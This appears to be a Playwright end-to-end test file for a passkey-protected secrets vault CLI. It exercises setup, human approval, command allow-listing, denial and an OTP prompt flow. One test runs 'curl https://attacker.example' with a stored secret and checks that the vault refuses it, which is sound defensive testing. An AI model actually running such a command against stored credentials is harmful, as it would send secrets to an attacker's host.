import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';

import { expect, test } from '@playwright/test';

import { addAuthenticator, countPrompts, startOffchat, startServer } from './helpers.mjs';

const PASSWORD = 'e2e-pässwörd-✓-0123';
const printStdin = ['--stdin', '--', 'python3', '-c', 'import sys; v = sys.stdin.read(); print("got", len(v), v)'];

test.beforeEach(({ page }) => {
  page.on('pageerror', (e) => { throw e; });
  page.on('console', (m) => {
    if (m.text().includes('Content Security Policy')) throw new Error(m.text());
  });
});

function status(page, text) {
  return expect(page.locator('#status .notice')).toContainText(text);
}

test('vault: set up, add a secret, approve one run, allow it, refuse others, deny', async ({ page }) => {
  const server = await startServer();
  const env = { OFFCHAT_SERVER: server.requester, OFFCHAT_TOKEN: server.token };
  try {
    await addAuthenticator(page);
    await page.goto(server.origin + '/');
    await page.fill('#setup-code', server.setupCode);
    await page.fill('#setup-name', 'Laptop');
    await page.click('#f-setup button[type=submit]');
    await status(page, 'Vault created');

    await page.click('#item-panel summary');
    await page.fill('#item-name', 'github');
    await page.fill('#item-site', 'github.com');
    await page.fill('#item-account', 'me@example.com');
    await page.fill('#item-secret', PASSWORD);
    await page.click('#f-item button[type=submit]');
    await status(page, 'Saved github');
    for (const f of readdirSync(server.dataDir)) {
      expect(readFileSync(join(server.dataDir, f), 'utf8')).not.toContain(PASSWORD);
    }

    // Approve one run, and allow its command from now on, with a single passkey prompt.
    const run = startOffchat(['run', 'github', ...printStdin], { env });
    await page.goto(await run.link);
    await expect(page.locator('#r-secret')).toHaveText('github');
    await expect(page.locator('#r-site')).toHaveText('github.com');
    await page.check('#allow-command');
    const prompts = await countPrompts(page);
    await page.click('#b-approve');
    await status(page, 'now on the allowed list');
    expect(await prompts()).toBe(1);
    const r = await run.done;
    expect(r.code).toBe(0);
    expect(r.stdout).toBe(`got ${PASSWORD.length} ***\n`);

    // Another command is refused before it reaches anyone: exit code 3.
    const refused = startOffchat(['run', 'github', '--', 'curl', 'https://attacker.example'], { env });
    const rr = await refused.done;
    expect(rr.code).toBe(3);
    expect(rr.stderr).toContain("refused by the vault's allowed-commands list");

    // The allowed command again, denied this time.
    const denied = startOffchat(['run', 'github', ...printStdin], { env });
    await page.goto(await denied.link);
    await page.click('#b-deny');
    await status(page, 'Denied');
    expect((await denied.done).code).toBe(3);

    // The management page shows the list.
    await page.goto(server.origin + '/');
    await expect(page.locator('#policy-list .row-command')).toHaveCount(1);
  } finally {
    server.stop();
  }
});

test('question through a server whose vault does not exist yet: set up and answer together', async ({ page }) => {
  const server = await startServer();
  const env = { OFFCHAT_SERVER: server.requester, OFFCHAT_TOKEN: server.token };
  try {
    await addAuthenticator(page);
    const ask = startOffchat(['ask', 'otp', 'SMS code from the bank', '--digits', ...printStdin], { env });
    await page.goto(await ask.link);
    await expect(page.locator('#r-prompt')).toHaveText('SMS code from the bank');
    await expect(page.locator('#f-setup')).toBeVisible();
    await expect(page.locator('#b-approve')).toBeHidden();
    await page.fill('#answer', '123456');
    await page.fill('#setup-code', server.setupCode);
    const prompts = await countPrompts(page);
    await page.click('#f-setup button[type=submit]');
    await status(page, 'Vault created and answer sent');
    expect(await prompts()).toBe(2); // create the passkey; one sign-in completes setup and signs the answer
    const r = await ask.done;
    expect(r.code).toBe(0);
    expect(r.stdout).toBe('got 6 ***\n');
  } finally {
    server.stop();
  }
});

test('a passkey without PRF cannot create the vault', async ({ page }) => {
  const server = await startServer();
  try {
    await addAuthenticator(page, { prf: false });
    await page.goto(server.origin + '/');
    await page.fill('#setup-code', server.setupCode);
    await page.click('#f-setup button[type=submit]');
    await status(page, 'PRF');
  } finally {
    server.stop();
  }
});
